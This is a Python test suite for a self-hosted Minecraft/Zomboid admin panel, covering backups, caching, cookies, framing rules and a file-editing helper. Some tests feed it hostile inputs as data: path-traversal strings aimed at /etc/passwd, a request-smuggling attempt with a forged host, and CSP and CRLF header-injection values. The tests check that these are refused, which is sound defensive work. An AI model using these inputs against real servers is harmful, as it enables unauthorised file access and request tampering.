        self.assertEqual(self.ask("/api/minecraft/stop", {})[0], 200)
        self.assertEqual(self.ask("/api/state")[1]["job"]["steps"][0]["id"], "warning")
        self.assertEqual(self.calls(), [])  # not stopped at once

    def test_a_server_that_hangs_can_be_stopped(self):
        self.sign_in()
        self.game.silent = 99
        self.assertEqual(self.ask("/api/state")[1]["status"], "not answering")
        self.assertEqual(self.ask("/api/minecraft/stop", {})[0], 200)
        self.assertEqual(self.calls(), ["--no-ask-password --no-block stop minecraft.service"])

    def test_delete_a_backup(self):
        self.sign_in()
        def delete(ident):
            return self.ask("/api/minecraft/delete", {"backup": ident})[0]
        def started():
            with open(os.path.join(self.dir, "calls")) as f:
                return [c for c in f.read().splitlines() if "minecraft-delete" in c]
        for wrong in ("2026-12-18-12-01", "../x", "", "2026-12-18-12-00.service"):
            self.assertEqual(delete(wrong), 404)
        self.put("backup", "activating")
        self.assertEqual(delete("2026-12-18-12-00"), 409)
        self.put("backup", "inactive")
        self.assertEqual(started(), [])
        self.assertEqual(delete("2026-12-18-12-00"), 200)
        self.assertEqual(started(), ["--no-ask-password start minecraft-delete@2026-12-18-12-00.service"])
        self.put("list", "server-2026-12-18-12-00.tar.gz 200\n")
        self.assertEqual(delete("2026-12-18-12-00"), 409)  # the last one stays
        self.assertEqual(len(started()), 1)

    def test_a_refresh_asks_little(self):
        self.stop()
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        config["servers"][0]["log_seconds"] = 60
        self.put("config", json.dumps(config))
        self.launch()
        self.sign_in()
        self.ask("/api/state")
        self.put("calls", "")
        self.ask("/api/state?cursor=s=1;i=1")
        with open(os.path.join(self.dir, "calls")) as f:
            self.assertEqual(len(f.read().splitlines()), 2)  # one for systemd, one for the console
        self.put("backup", "activating")  # a backup starts, so the logs are read again
        self.put("lastbackup", "ERROR: it broke")
        state = self.ask("/api/state")[1]["backups"]
        self.assertEqual((state["running"], state["problem"]), (True, "ERROR: it broke"))

    def test_a_job_cut_off_by_a_panel_restart(self):
        self.sign_in()
        self.assertIsNone(self.ask("/api/state")[1]["job"])
        self.stop()
        self.put("busy-minecraft", "")  # left behind, because the panel stopped in the middle
        self.launch()
        job = self.ask("/api/state")[1]["job"]
        self.assertEqual((job["step"], "restarted halfway" in job["error"]), ("failed", True))
        self.assertFalse(os.path.exists(os.path.join(self.dir, "busy-minecraft")))
        self.assertEqual(self.ask("/api/minecraft/stop", {})[0], 200)  # and nothing is stuck
        self.assertTrue(os.path.exists(os.path.join(self.dir, "busy-minecraft")))
        for _ in range(100):
            job = self.ask("/api/state")[1]["job"]
            if "ended" in job:
                break
            time.sleep(0.05)
        self.assertEqual(job["step"], "done")
        self.assertFalse(os.path.exists(os.path.join(self.dir, "busy-minecraft")))

    def test_the_browser_keeps_files_until_they_change(self):
        self.assertEqual(self.ask("/app.js")[0], 200)
        tag = self.headers["ETag"]
        self.assertEqual(self.ask("/app.js", headers={"If-None-Match": "W/" + tag}), (304, b""))
        self.assertEqual(self.ask("/app.js", headers={"If-None-Match": '"other"'})[0], 200)
        self.assertEqual(self.ask("/api/state")[0], 401)
        self.assertEqual(self.headers["Cache-Control"], "no-store")

    def test_answers_come_right_away_and_small(self):
        self.sign_in()
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        self.addCleanup(conn.close)

        def get(path, **headers):
            conn.request("GET", path, headers={"Cookie": self.cookie, **headers})
            r = conn.getresponse()
            return r, r.read()
        took = []
        for _ in range(9):
            began = time.perf_counter()
            self.assertEqual(get("/api/nothing")[0].status, 404)
            took.append(time.perf_counter() - began)
        self.assertLess(sorted(took)[4], 0.025)  # it was 0.04 while the body waited for the head to be confirmed
        for path in ("/", "/app.js", "/style.css", "/patch-notes.md"):
            whole, packed = get(path), get(path, **{"Accept-Encoding": "gzip, br"})
            self.assertEqual((whole[0].headers["Content-Encoding"], packed[0].headers["Content-Encoding"]), (None, "gzip"))
            self.assertEqual((gzip.decompress(packed[1]), packed[0].headers["ETag"]), (whole[1], whole[0].headers["ETag"]))
            self.assertLess(len(packed[1]), len(whole[1]) / 2)
        self.assertIsNone(get("/app.js", **{"Accept-Encoding": "gzip;q=0, br"})[0].headers["Content-Encoding"])
        self.assertIsNone(get("/inter.woff2", **{"Accept-Encoding": "gzip"})[0].headers["Content-Encoding"])  # it's small already
        line = {"__CURSOR": "s=1;i=1", "__REALTIME_TIMESTAMP": "1797616895093177", "MESSAGE": "x" * 3000}
        self.put("journal", "\n".join([json.dumps(line)] * 3))
        r, data = get("/api/state", **{"Accept-Encoding": "gzip"})
        self.assertEqual((r.headers["Content-Encoding"], len(json.loads(gzip.decompress(data))["log"]["lines"])), ("gzip", 3))

    def test_a_refused_question_cannot_spoil_the_next(self):
        with socket.create_connection(("127.0.0.1", self.port), timeout=10) as sock:
            inside = b"GET / HTTP/1.1\r\nHost: localhost:%d\r\n\r\n" % self.port
            sock.sendall(b"POST /api/login HTTP/1.1\r\nHost: evil.example\r\nContent-Length: %d\r\n\r\n" % len(inside))
            answer = sock.recv(65536)
            while b'"unknown host"' not in answer:
                answer += sock.recv(65536)
            self.assertIn(b"Connection: close", answer)
            try:
                sock.sendall(inside)
                self.assertEqual(sock.recv(65536), b"")  # the rest isn't taken for a new question
            except ConnectionError:
                pass

    def test_a_full_disk_does_not_keep_you_out(self):
        for name in ("sessions.json.new", "known.json.new"):
            os.mkdir(os.path.join(self.dir, name))  # so nothing can be written there
        self.sign_in()
        self.assertEqual(self.ask("/api/state")[0], 200)

    def test_patch_notes(self):
        self.sign_in()
        heads = [line for line in self.ask("/patch-notes.md")[1].decode().splitlines() if line.startswith("## ")]
        found = [re.fullmatch(r"## (\d+\.\d+\.\d+): .+ \((\d{4}-\d\d-\d\d)\)", h) for h in heads]
        self.assertTrue(all(found), heads)  # the page reads them in this shape
        order = [([int(n) for n in m[1].split(".")], m[2]) for m in found]
        self.assertEqual(order, sorted(order, reverse=True))
        self.assertEqual(len(order), len({m[1] for m in found}))
        self.assertEqual(self.ask("/api/state")[1]["version"], found[0][1])

    def test_console(self):
        self.sign_in()
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "/list"})[1]["reply"], "There are 1 players")
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "long"})[1]["reply"], "x" * 4096 + "y" * 10)
        for bad in ("", "a\nb", 5, None):
            self.assertEqual(self.ask("/api/minecraft/command", {"command": bad})[0], 400)
        self.assertEqual(self.game.commands, ["list", "long"])
        self.put("minecraft-rcon", "wrong")
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "list"})[0], 502)
        self.assertEqual(self.ask("/api/zomboid/start", {})[0], 409)

    def test_about(self):
        """What other apps can count on: API.md lists what there is, and each server says what it can do."""
        self.assertEqual(self.ask("/api/about")[0], 401)
        with open(os.path.join(ROOT, "API.md")) as f:
            listed = re.findall(r"^\| `(GET|POST) (/api/[^`]+)`", f.read(), re.M)
        self.assertGreater(len(listed), 20)
        for kind, path in listed:  # all of them exist, and need a sign-in
            path = path.replace("UUID", "a" * 32).replace("ID", "minecraft").replace("=CURSOR", "=s")
            if path not in ("/api/login", "/api/logout", "/api/join", "/api/pair"):  # join and pair are ways to sign in
                self.assertEqual(self.ask(path, {} if kind == "POST" else None)[0], 401, path)
        self.sign_in()
        about = self.ask("/api/about")[1]
        self.assertEqual((about["api"], about["name"], about["version"]), (2, "homebase", panel.version()))
        minecraft, zomboid = about["servers"]
        self.assertEqual((minecraft["game"], zomboid["installed"], zomboid["can"]), ("minecraft", False, []))
        self.assertLessEqual({"power", "count", "console", "chat", "rules", "players", "files", "updates", "backups", "restore"}, set(minecraft["can"]))
        self.assertEqual(self.ask("/api/state")[1]["can"], minecraft["can"])
        add_clients(self.dir)
        for kind, path in listed:
            if kind == "GET" and not re.search("skin|person|picture|download", path):  # those have tests of their own
                self.assertEqual(self.ask(path.replace("ID", "minecraft").replace("&cursor=CURSOR", ""))[0], 200, path)

    APP = "https://homebase.tail1234.ts.net"

    def test_only_the_app_that_shows_it_can_frame_it(self):
        """A panel can be shown inside another panel's phone app, one that the address names. See pcs.js."""
        def framers(path):
            self.assertIn(self.ask(path)[0], (200, 401, 404))
            return re.search(r"frame-ancestors ([^;]*)$", self.headers["Content-Security-Policy"])[1]
        for path in ("/", "/here.html"):
            self.assertEqual(framers(path), "'none'")
            for app in (self.APP, "https://a.example:8443"):
                self.assertEqual(framers(f"{path}?app={quote(app)}"), app)
            for odd in ("", "*", "https:", "https://*", "https://*.ts.net", "http://a.example", "https://a.example/", "https://a.example https://b.example", "https://a.example; script-src *",
                        "https://a.example\r\nX: y", "https://A.example", "https://a.example:123456", "https://-a", "https://a.example,https://b.example", "'self'", "https://" + "a" * 300):
                self.assertEqual(framers(f"{path}?app={quote(odd)}"), "'none'", odd)
            for first in ("", "x", quote(self.APP)):  # the page itself reads the first one
                self.assertEqual(framers(f"{path}?app={first}&app={quote(self.APP)}"), "'none'", first)
        for path in ("/api/setup", "/api/state", "/app.js", "/manifest.webmanifest", "/nothing"):
            self.assertEqual(framers(f"{path}?app={quote(self.APP)}"), "'none'", path)
        self.assertIn(b"<title>homebase</title>", self.ask("/here.html")[1])

    def test_a_sign_in_inside_an_app_only_works_there(self):
        inside, other = {"X-Classypanel-App": self.APP}, {"X-Classypanel-App": "https://b.example"}
        self.assertEqual(self.ask("/api/login", {"password": "correct horse"}, inside)[0], 200)
        made = self.headers.get_all("Set-Cookie")
        self.assertEqual([c.split("=")[0] for c in made], ["classypanel-app", "classypanel-device-app"])
        for cookie in made:
            self.assertTrue(cookie.endswith("; HttpOnly; Secure; SameSite=None; Partitioned"), cookie)
        app = made[0].split(";")[0]
        see = lambda cookie, headers={}, path="/api/state": self.ask(path, headers={"Cookie": cookie, **headers})[0]
        self.assertEqual(see(app, inside), 200)
        self.assertEqual((see(app), see(app, other)), (401, 401))  # not on its own, and not in another app
        as_usual = app.replace("classypanel-app=", "classypanel=")
        self.assertEqual((see(as_usual), see(as_usual, inside)), (401, 401))
        token = app.split("=")[1]
        self.assertEqual((see("classypanel=" + token[:43]), see("classypanel-app=" + token[:43], inside)), (401, 401))
        self.assertEqual(see("classypanel-app=" + token[:43] + panel.app_mark("https://b.example"), other), 401)
        self.sign_in()
        normal = self.cookie
        self.assertEqual((see(normal), see(normal, inside), see(normal.replace("=", "-app=", 1), inside)), (200, 401, 401))
        # A picture or a download is asked for by the browser itself, so without the header. It works with the cookie, and nothing else does.
        self.assertNotEqual(see(app, path="/api/minecraft/skin?name=BlockyBea"), 401)
        self.assertEqual(see(app, path="/api/minecraft/copies/windows?x"), see(normal, path="/api/minecraft/copies/windows?x"))
        self.assertEqual((see(app, path="/api/about"), see(app, path="/api/minecraft/events")), (401, 401))
        self.assertEqual(self.ask("/api/minecraft/start", {}, {"Cookie": app})[0], 401)
        self.assertEqual(self.ask("/api/minecraft/start", {}, {"Cookie": app, **inside, "X-Classypanel": ""})[0], 403)
        for odd in ("", "x", "http://a.example", self.APP + "/"):
            self.assertEqual(see(app, {"X-Classypanel-App": odd}), 400, odd)
        # signing out in the app leaves the other one alone
        self.assertEqual(self.ask("/api/logout", {}, {"Cookie": app, **inside})[0], 200)
        self.assertRegex(self.headers["Set-Cookie"], "^classypanel-app=; Path=/; Max-Age=0; .*Partitioned$")
        self.assertEqual((see(app, inside), see(normal)), (401, 200))

    def test_scripts_can_start(self):
        with open(os.path.join(ROOT, "app/static/index.html")) as f:
            loaded = re.findall(r'<script src="/([\w.]+)"', f.read())
        self.assertLess(loaded.index("settings.js"), loaded.index("app.js"))
        for names in (["sw.js"], ["suggest.js", "logo.js"], loaded):  # these share their names on the page
            text = ""
            for name in names:
                if name in ("commands.js", "names.js"):
                    continue  # lists.py makes those
                with open(os.path.join(ROOT, "app/static", name)) as f:
                    text += f.read() + "\n"
            self.assertEqual(named_twice(text), [], names)
        self.assertEqual(named_twice("const a = 1;\nfunction b() { let a = /[{]/; }\nlet c, { d, e: b } = f(1, 2), a;"), ["b", "a"])
        self.assertEqual(named_twice("x((a, b) => { const c = 1; let b; }); function d(e) { if (e) { let e; } const e = 2; }"), ["b", "e"])

    @unittest.skipUnless(shutil.which("node"), "node isn't installed")
    @unittest.skipUnless(os.path.exists(os.path.join(ROOT, "tests/lists/names.js")), "no console lists: python3 app/lists.py make 26.4 tests/lists")
    def test_page_opens(self):
        for phone in ([], ["app"], ["iphone"], ["android"]):
            result = subprocess.run(["node", os.path.join(ROOT, "tests/page.js"), *phone], capture_output=True, text=True, timeout=240)
            self.assertEqual((result.returncode, result.stdout), (0, "ok\n"), result.stderr)

    def test_page(self):
        for path in panel.FILES:
            self.assertEqual(self.ask(path)[0], 200)
        with open(os.path.join(ROOT, "app/static/index.html")) as f:
            listed = re.findall(r'\bid="(\w+)"', f.read())
        ids = set(listed)
        self.assertEqual([one for one in ids if listed.count(one) > 1], [])  # two with one id: the page would fill the wrong one
        used = set()
        for name in ("app.js", "settings.js", "zomboid.js"):
            with open(os.path.join(ROOT, "app/static", name)) as f:
                used |= set(re.findall(r"\$\('(\w+)'\)", f.read()))
        self.assertEqual(used - ids, set())


class FilesTest(PanelTest):
    """The files page: the real panel talking to the real helper, on a made-up server folder."""

    def setUp(self):
        self.base = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.base)
        for folder in ("mods", "config/deep", "myworld/region", "logs"):
            os.makedirs(f"{self.base}/server/{folder}")
        self.file("server.properties", "motd=hi\nrcon.password=SECRET\nlevel-name=myworld\nenable-rcon=true\n")
        self.file("config/a.json", '{"x": 1}')
        self.file("config/b.toml", "x = 1\n")
        self.file("myworld/level.dat", "x")
        self.file("myworld/paper.yml", "x")
        self.file("start.sh", "x")
        os.symlink("/etc", f"{self.base}/server/config/etc")
        self.file(LAUNCHER, "old launcher")
        os.makedirs(f"{self.base}/jdk/bin")
        with open(f"{self.base}/jdk/release", "w") as f:
            f.write('JAVA_VERSION="25.0.1"\n')
        with open(f"{self.base}/jdk/bin/java", "w") as f:
            f.write(FAKE_JAVA)
        os.chmod(f"{self.base}/jdk/bin/java", 0o755)
        with open(f"{self.base}/command", "w") as f:
            f.write(f"{self.base}/jdk/bin/java -Xmx5G -jar {LAUNCHER} nogui\n")
        self.file("mods/lithium-1.jar", self.mod("lithium", "1"))
        self.file("mods/spark.jar", self.mod("spark", "1"))
        os.makedirs(f"{self.base}/panel-files/incoming/1.packs")  # left by an upload that was cut short
        super().setUp()
        sock = os.path.join(self.dir, "files.sock")
        env = {"PATH": "/usr/bin:/bin", "MC_BASE": self.base, "FILES_SOCKET": sock, "MIN_FREE": "0", "MC_COMMAND": f"{self.base}/command", "TEST_TICKS": "0", "JVMS": f"{self.base}/jvms"}
        self.helper_env = env
        helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/files.py"], env=env,
                                  stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        self.addCleanup(helper.communicate)
        self.addCleanup(helper.terminate)
        self.assertEqual(helper.stdout.readline(), "ready\n")
        self.sign_in()

    def settings(self, config):
        config["servers"][0]["files_socket"] = os.path.join(self.dir, "files.sock")
        config.setdefault("watch_seconds", 0.5)

    def file(self, path, data=None):
        path = f"{self.base}/server/{path}"
        if data is None:
            with open(path) as f:
                return f.read()
        with open(path, "wb") as f:
            f.write(data if isinstance(data, bytes) else data.encode())

    def mod(self, ident, version, inside="fabric.mod.json", **more):
        out = io.BytesIO()
        with zipfile.ZipFile(out, "w") as z:
            z.writestr(zipfile.ZipInfo(inside, (2026, 1, 1, 0, 0, 0)), json.dumps({"id": ident, "name": ident.title(), "version": version, **more}))
        return out.getvalue()

    def do(self, op, **request):
        return self.ask("/api/minecraft/files", {"op": op, **request})

    def send(self, kind, name, data, **headers):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=10)
        conn.request("POST", "/api/minecraft/upload?" + urlencode({"kind": kind, "file": name}), data,
                     {"Cookie": self.cookie, "X-Classypanel": "1", **headers})
        r = conn.getresponse()
        reply = json.loads(r.read())
        conn.close()
        return r.status, reply

    def arm(self):
        return panel.ask_helper(os.path.join(self.dir, "files.sock"), {"op": "arm"})

    def apply(self):
        self.arm()
        return self.start()

    def start(self):
        """What systemd runs just before Minecraft starts, for any reason."""
        return subprocess.run([sys.executable, "-I", f"{ROOT}/app/files.py", "apply"], env=self.helper_env,
                              capture_output=True, text=True, check=True).stdout

    def mods(self):
        folder = f"{self.base}/server/mods"
        return sorted(name for name in os.listdir(folder) if name[0] != ".") if os.path.isdir(folder) else []  # a world that is all new has none yet

    def test_off_limits(self):
        for bad in ("..", "../backups", "/etc", "config/../..", "config/etc", "myworld", "mods", "logs", "config//deep"):
            self.assertEqual(self.do("read", path=bad)[0], 403, bad)
        for bad in ("config/etc/passwd", "myworld/paper.yml", "config/\0.json"):
            self.assertEqual(self.do("read", path=bad)[0], 403, bad)
        self.assertEqual(self.do("read", path="start.sh")[0], 404)

    def test_edit_and_old_versions(self):
        _, opened = self.do("read", path="config/a.json")
        status, saved = self.do("write", path="config/a.json", text='{"x": 2}', mark=opened["mark"])
        self.assertEqual((status, self.file("config/a.json"), len(saved["versions"])), (200, '{"x": 2}', 1))
        old = self.do("read", path="config/a.json", version=saved["versions"][0])[1]
        self.assertEqual((old["text"], old["mark"]), ('{"x": 1}', saved["mark"]))
        self.assertEqual(self.do("write", path="config/a.json", text="{}", mark=opened["mark"])[0], 409)
        self.assertEqual(self.do("write", path="config/a.json", text='{"x": ', mark=saved["mark"])[0], 422)
        mark = self.do("read", path="config/b.toml")[1]["mark"]
        self.assertEqual(self.do("write", path="config/b.toml", text="x = ", mark=mark)[0], 422)
        self.assertEqual(self.file("config/a.json"), '{"x": 2}')

    def test_backup_that_failed_its_test(self):
        with unittest.mock.patch.object(panel, "last_problem", side_effect=[None, "ERROR: server-2026-12-01-00-00.tar.gz didn't pass its test.", "ERROR: no room"]):
            self.assertEqual([panel.failed_test("x") for _ in range(3)], [None, "2026-12-01-00-00", "unknown"])

    def test_settings_wait_for_a_restart(self):
        waiting = lambda: self.ask("/api/state")[1]["unapplied"]  # noqa: E731

        def save(text):
            mark = self.do("read", path="server.properties")[1]["mark"]
            self.assertEqual(self.do("write", path="server.properties", text=text, mark=mark)[0], 200)
        self.assertEqual(waiting(), [])
        save("motd=new\nlevel-name=myworld\nwhite-list=true\n")
        self.assertEqual(waiting(), ["motd"])  # the whitelist works right away
        save("motd=newer\nlevel-name=myworld\npvp=true\n")
        self.assertEqual(waiting(), ["motd", "pvp"])
        with open(os.path.join(self.dir, "unapplied.json")) as f:
            self.assertNotIn("SECRET", f.read())
        save("motd=hi\nlevel-name=myworld\n")  # back to what the game is using
        self.assertEqual(waiting(), [])
        save("motd=new\nlevel-name=myworld\n")
        self.put("since", "12345")  # it restarted
        self.assertEqual(waiting(), [])
        self.put("active", "inactive")
        save("motd=newest\nlevel-name=myworld\n")
        self.assertEqual(waiting(), [])  # it's read at the next start anyway
        self.put("active", "active")
        self.assertEqual(waiting(), [])

    def test_whitelist_switch_keeps_saved_settings(self):
        mark = self.do("read", path="server.properties")[1]["mark"]
        self.do("write", path="server.properties", text="motd=new\nlevel-name=myworld\nwhite-list=false\n", mark=mark)
        # Minecraft writes back what it started with
        self.game.then = lambda text: self.file("server.properties", "level-name=myworld\nmotd=hi\nrcon.password=SECRET\nenable-rcon=true\nwhite-list=true\n") if text == "whitelist on" else None
        self.assertEqual(self.ask("/api/minecraft/command", {"command": "/whitelist on"})[0], 200)
        self.assertEqual(self.file("server.properties"), "level-name=myworld\nmotd=new\nwhite-list=true\nrcon.password=SECRET\nenable-rcon=true\n")

    def test_what_fills_the_disk(self):
        ask, disk = lambda: panel.ask_helper(os.path.join(self.dir, "files.sock"), {"op": "room"}), {}  # noqa: E731
        first = ask()["worlds"]
        self.assertGreater(first, 0)
        deadline = time.time() + 20
        while "worlds" not in disk and time.time() < deadline:  # it's counted in the background
            time.sleep(0.1)
            disk = self.ask("/api/state")[1]["disk"]
        self.assertEqual(disk["worlds"], first)
        self.assertEqual(disk["backups"], sum(b["size"] for b in self.ask("/api/state")[1]["backups"]["items"]))
        self.assertLessEqual(disk["worlds"] + disk["backups"], disk["used"])
        self.assertLessEqual(disk["used"] + disk["free"], disk["total"])

    def test_another_world(self):
        names = lambda: [(w["name"], w["now"]) for w in self.do("extras")[1]["worlds"]]  # noqa: E731
        waits = lambda: [(c["do"], c["kind"], c["file"]) for c in self.do("extras")[1]["pending"]]  # noqa: E731
        os.makedirs(f"{self.base}/server/myworld/datapacks")
        self.file("myworld/datapacks/graves.zip", "x")
        self.assertEqual(names(), [("myworld", True)])
        for bad in ("", "../x", "a/b", ".hidden", "x" * 41, "mods", "myworld", "MyWorld", None):
            self.assertIn(self.do("world", do="new", name=bad)[0], (400, 409), bad)
        self.assertEqual(self.do("world", do="new", name="Sky Islands", seed="a=b")[0], 200)
        self.assertEqual(waits(), [("new", "worlds", "Sky Islands")])
        self.start()  # a restart that wasn't asked for here changes nothing
        self.assertIn("level-name=myworld\n", self.file("server.properties"))
        self.apply()
        said = self.file("server.properties")
        self.assertIn("level-name=Sky Islands\n", said)
        self.assertIn("level-seed=a\\=b\n", said)
        self.assertIn("rcon.password=SECRET\n", said)
        self.assertEqual(self.file("Sky Islands/datapacks/graves.zip"), "x")
        self.file("Sky Islands/level.dat", "x")
        self.assertEqual((names(), waits()), ([("Sky Islands", True), ("myworld", False)], []))
        # Undo goes back, and the new one stays
        self.do("undo")
        self.assertEqual(waits(), [("use", "worlds", "myworld")])
        self.apply()
        self.assertEqual(names(), [("myworld", True), ("Sky Islands", False)])
        # The trash, and out of it again
        self.assertEqual(self.do("world", do="remove", name="myworld")[0], 409)
        self.do("world", do="use", name="Sky Islands")
        self.assertEqual(self.do("world", do="remove", name="Sky Islands")[0], 409)
        self.do("cancel", kind="worlds", file="Sky Islands")
        self.assertEqual(waits(), [])
        self.assertEqual(self.do("world", do="remove", name="Sky Islands")[0], 200)
        thrown = [one for one in self.do("extras")[1]["trash"] if one["kind"] == "worlds"]
        self.assertEqual((names(), [one["file"] for one in thrown]), ([("myworld", True)], ["Sky Islands"]))
        self.assertEqual(self.do("restore", kind="worlds", id=thrown[0]["id"])[0], 200)
        self.assertEqual(names(), [("myworld", True), ("Sky Islands", False)])
        self.assertEqual(self.do("world", do="use", name="nothing")[0], 404)

    def test_a_new_world_of_another_kind(self):
        for bad in ({"type": "debug"}, {"type": 3}):
            self.assertEqual(self.do("world", do="new", name="Flat", **bad)[0], 400)
        self.do("world", do="new", name="Flat", type="minecraft:flat", hardcore=True, structures=False)
        self.apply()
        said = self.file("server.properties")
        for line in ("level-type=minecraft\\:flat\n", "hardcore=true\n", "generate-structures=false\n", "level-name=Flat\n"):
            self.assertIn(line, said)
        # Back in the world you had, it isn't hardcore any more
        root = lambda hard: gzip.compress(b"\x0a\0\0\x0a\0\4Data" + b"\1\0\x08hardcore" + bytes([hard]) + b"\0\0")  # noqa: E731
        self.file("myworld/level.dat", root(0))
        self.file("Flat/level.dat", root(1))
        for name, hard in (("myworld", "false"), ("Flat", "true")):
            self.do("world", do="use", name=name)
            self.apply()
            self.assertIn(f"hardcore={hard}\n", self.file("server.properties"))
        # What isn't said stays the way it was
        self.do("world", do="new", name="Next")
        self.apply()
        self.assertIn("level-type=minecraft\\:flat\n", self.file("server.properties"))

    def test_the_whitelist_while_it_is_off(self):
        self.put("active", "inactive")
        self.game.commands.clear()
        for what, line in (("whitelist-on", "white-list=true"), ("whitelist-off", "white-list=false")):
            self.assertEqual(self.ask("/api/minecraft/player", {"do": what})[0], 200)
            said = self.file("server.properties")
            self.assertEqual((said.count("white-list="), said.count(line), "rcon.password=SECRET" in said), (1, 1, True))
        self.assertEqual(self.game.commands, [])
        self.put("active", "active")
        self.assertEqual(self.ask("/api/minecraft/player", {"do": "whitelist-on"})[0], 200)
        self.assertEqual(self.game.commands[-1], "whitelist on")

    def test_off_the_whitelist_is_out(self):
        off = lambda: (self.game.commands.clear(), self.assertEqual(self.ask("/api/minecraft/player", {"do": "disallow", "name": "Some_1"})[0], 200), list(self.game.commands))[2]  # noqa: E731
        self.assertEqual(off(), ["whitelist remove Some_1"])  # the whitelist is off, so they can stay
        self.file("server.properties", "white-list=true\n")
        self.file("whitelist.json", json.dumps([{"uuid": str(uuid.UUID("a" * 32)), "name": "Some_1"}]))
        self.assertEqual(off(), ["whitelist remove Some_1", "kick Some_1"])
        self.file("ops.json", json.dumps([{"uuid": str(uuid.UUID("a" * 32)), "name": "Some_1", "level": 4}]))
        self.assertEqual(off(), ["whitelist remove Some_1"])  # an operator can always join

    def test_another_resource_pack_has_another_sha1(self):
        self.file("server.properties", "resource-pack=http\\://x/old.zip\nresource-pack-sha1=" + "a" * 40 + "\n")
        def write(change):
            _, opened = self.do("read", path="server.properties")
            self.assertEqual(self.do("write", path="server.properties", text=change(opened["text"]), mark=opened["mark"])[0], 200)
            return self.file("server.properties")
        self.assertIn("resource-pack-sha1=" + "a" * 40, write(lambda text: text + "motd=new\n"))
        self.assertIn("resource-pack-sha1=\n", write(lambda text: text.replace("old.zip", "new.zip")))
        both = write(lambda text: text.replace("new.zip", "own.zip").replace("sha1=", "sha1=" + "b" * 40))
        self.assertIn("resource-pack-sha1=" + "b" * 40, both)  # someone who fills in both knows it themselves

    def test_console_password_stays_hidden(self):
        _, opened = self.do("read", path="server.properties")
        self.assertNotIn("SECRET", json.dumps(opened))
        self.assertEqual(opened["text"], "motd=hi\nlevel-name=myworld\n")
        for bad in ("rcon.password=x", " RCON.port=1", "enable-rcon=false", "rcon\\u002epassword=x", "a=b\\"):
            self.assertEqual(self.do("write", path="server.properties", text=bad, mark=opened["mark"])[0], 403, bad)
        _, saved = self.do("write", path="server.properties", text="motd=new", mark=opened["mark"])
        self.assertEqual(self.file("server.properties"), "motd=new\nrcon.password=SECRET\nenable-rcon=true\n")
        self.assertNotIn("SECRET", json.dumps(self.do("read", path="server.properties", version=saved["versions"][0])[1]))

    def test_mods_wait_for_a_restart(self):
        status, reply = self.send("mods", "lithium-2.jar", self.mod("lithium", "2"))
        self.assertEqual(status, 200, reply)
        self.assertEqual([(c["do"], c["file"]) for c in reply["pending"]], [("remove", "lithium-1.jar"), ("add", "lithium-2.jar")])
        self.do("off", kind="mods", file="spark.jar")
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])  # nothing moved yet
        self.assertIn("add mods/lithium-2.jar", self.apply())
        self.assertEqual(self.mods(), ["lithium-2.jar", "spark.jar.disabled"])
        after = self.do("extras")[1]
        self.assertEqual((after["pending"], [t["file"] for t in after["trash"]], after["undo"]), ([], ["lithium-1.jar"], True))
        self.assertEqual(self.do("undo")[0], 200)
        self.apply()
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])

    def test_cancel_and_trash(self):
        self.send("mods", "lithium-2.jar", self.mod("lithium", "2"))
        self.assertEqual(self.do("cancel", kind="mods", file="lithium-2.jar")[1]["pending"], [])
        trash = self.do("extras")[1]["trash"]
        self.assertEqual([t["file"] for t in trash], ["lithium-2.jar"])
        self.assertEqual(len(self.do("restore", kind="mods", id=trash[0]["id"])[1]["pending"]), 2)
        self.assertEqual(self.do("restore", kind="mods", id="1-../../x.jar")[0], 400)
        self.assertEqual(self.do("remove", kind="mods", file="nope.jar")[0], 404)

    def test_emptying_the_trash(self):
        self.assertEqual(self.do("empty")[0], 200)  # nothing there yet
        self.send("mods", "spark.jar", self.mod("spark", "2"))
        self.apply()
        self.send("mods", "new.jar", self.mod("new", "1"))
        self.do("cancel", kind="mods", file="new.jar")
        self.send("mods", "waits.jar", self.mod("waits", "1"))
        found = self.do("extras")[1]
        self.assertEqual((found["trash_all"]["count"], found["undo"]), (2, True))
        self.assertEqual(found["trash_all"]["size"], sum(t["size"] for t in found["trash"]))
        status, found = self.do("empty")
        self.assertEqual((status, found["trash"], found["trash_all"], found["undo"]), (200, [], {"count": 0, "size": 0}, False))
        self.assertEqual(self.do("undo")[0], 404)
        self.assertEqual(self.mods(), ["lithium-1.jar", "spark.jar"])
        self.assertEqual([c["file"] for c in found["pending"]], ["waits.jar"])  # what's waiting stays
        self.do("clear")
        self.do("off", kind="mods", file="spark.jar")
        self.apply()
        self.assertTrue(self.do("empty")[1]["undo"])  # turning it back on needs nothing from the trash

    def test_replace_the_same_file(self):
        self.send("mods", "spark.jar", self.mod("spark", "2"))
        self.apply()
        self.assertEqual(self.do("extras")[1]["mods"][1]["info"]["version"], "2")
        self.do("undo")
        self.apply()
        self.assertEqual(self.do("extras")[1]["mods"][1]["info"]["version"], "1")

    def test_datapacks(self):
        self.assertEqual(self.send("datapacks", "pack.zip", self.mod("x", "1"))[0], 422)
        self.assertEqual(self.send("datapacks", "pack.zip", self.mod("x", "1", "pack.mcmeta"))[0], 200)
        self.apply()
        self.assertEqual(os.listdir(f"{self.base}/server/myworld/datapacks"), ["pack.zip"])

    def pack(self, text="1", **more):
        return zipped(**{"pack.mcmeta": "{}", "data/x/function/a.mcfunction": text, **more})

    def waits(self):
        return sorted((c["do"], c["file"]) for c in self.do("extras")[1]["pending"])

    def test_one_zip_of_datapacks(self):
        os.makedirs(f"{self.base}/server/myworld/datapacks")
        for name in ("leaf decay v2.0.9 (MC 26.4).zip", "mob heads v1.0.0 (MC 26.4).zip", "name colors v1.0.5 (MC 26.4).zip",
                     "Own Pack.zip", "wood v1.0.0 (MC 26.4).zip"):
            self.file(f"myworld/datapacks/{name}", self.pack(name))
        info = next(i["info"] for i in self.do("extras")[1]["datapacks"] if i["file"].startswith("leaf"))
        self.assertEqual((info["name"], info["version"], info["made"]), ("leaf decay", "2.0.9", "26.4"))
        # The same files in a zip made at another time still count as the same.
